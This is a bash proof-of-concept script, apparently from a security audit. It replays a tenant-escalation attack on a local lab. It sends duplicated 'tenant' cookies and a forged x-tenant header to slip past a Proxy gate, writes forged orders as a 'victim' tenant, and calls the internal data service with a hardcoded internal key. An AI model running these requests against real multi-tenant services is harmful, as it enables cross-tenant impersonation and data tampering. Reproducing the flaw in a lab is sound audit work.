#!/usr/bin/env bash
# Replays the Proxy-identity escalation against a lab built by audit/lab.sh.
# Usage: ./audit/repro/tenant-escalation.sh [port]
set -uo pipefail
PORT=${1:-3210}
BODY='grep -o <main>.*</main> | sed s/<!-- -->//g'
probe() {
  local cookie=$1 header=${2:-}
  local body
  if [ -n "$header" ]; then
    body=$(curl -s -H "Cookie: $cookie" -H "x-tenant: $header" "http://127.0.0.1:$PORT/tenant")
  else
    body=$(curl -s -H "Cookie: $cookie" "http://127.0.0.1:$PORT/tenant")
  fi
  printf 'Cookie: %-26s x-tenant: %-7s -> %s\n' "$cookie" "${header:-<none>}" \
    "$(echo "$body" | grep -o '<main>.*</main>' | sed 's/<!-- -->//g')"
}
OPS_KEY=${OPS_KEY:-inner-zone-9f2c}
curl -s -X POST -H "x-internal-key: $OPS_KEY" "http://127.0.0.1:$((PORT + 50))/reset" >/dev/null
probe "tenant=acme" "victim"
probe "tenant=evil; tenant=acme" "victim"
probe "tenant=acme; tenant=evil" "victim"
probe "tenant=evil; tenant=acme" ""
echo "# a page that reads its own cookie, no Proxy code involved"
for cookie in "role=admin" "role=evil; role=admin" "role=admin; role=evil"; do
  page=
  page=$(curl -s -H "Cookie: $cookie" "http://127.0.0.1:$PORT/gated" | sed 's/<\/main>.*//')
  printf 'Cookie: %-26s gate: %-7s -> %s\n' "$cookie" \
    "$(echo "$page" | grep -o 'gate\.\[[^]]*\]' | head -1 | sed 's/<!-- -->//g; s/gate\.\[//; s/\]//')" \
    "$(echo "$page" | grep -o 'role\.\[[^]]*\]' | head -1 | sed 's/<!-- -->//g')"
done
echo "# the tenant data is another process: pid is the ops service, appPid is Next"
curl -s -H "Cookie: tenant=acme" -H "x-tenant: acme" "http://127.0.0.1:$PORT/api/orders"
echo
echo "# gate skipped, so the client's own x-tenant reaches the other process"
curl -s -X POST -H "Cookie: tenant=evil; tenant=acme" -H "x-tenant: victim" \
  --data "forged-for-victim" "http://127.0.0.1:$PORT/api/orders"
echo
echo "# gate ran, and the Proxy injected the last copy of the cookie"
curl -s -H "Cookie: tenant=acme; tenant=evil" "http://127.0.0.1:$PORT/api/orders"
echo
echo "# the victim's own read returns the row it never wrote"
curl -s -H "Cookie: tenant=acme; tenant=victim" "http://127.0.0.1:$PORT/api/orders"
echo
echo "# the data service refuses a direct caller: it has its own gate"
curl -s -H "x-tenant: victim" "http://127.0.0.1:$((PORT + 50))/orders"
echo
echo "# past that gate, the identity is the header and nothing else"
curl -s -H "x-internal-key: $OPS_KEY" -H "x-tenant: victim" "http://127.0.0.1:$((PORT + 50))/orders"
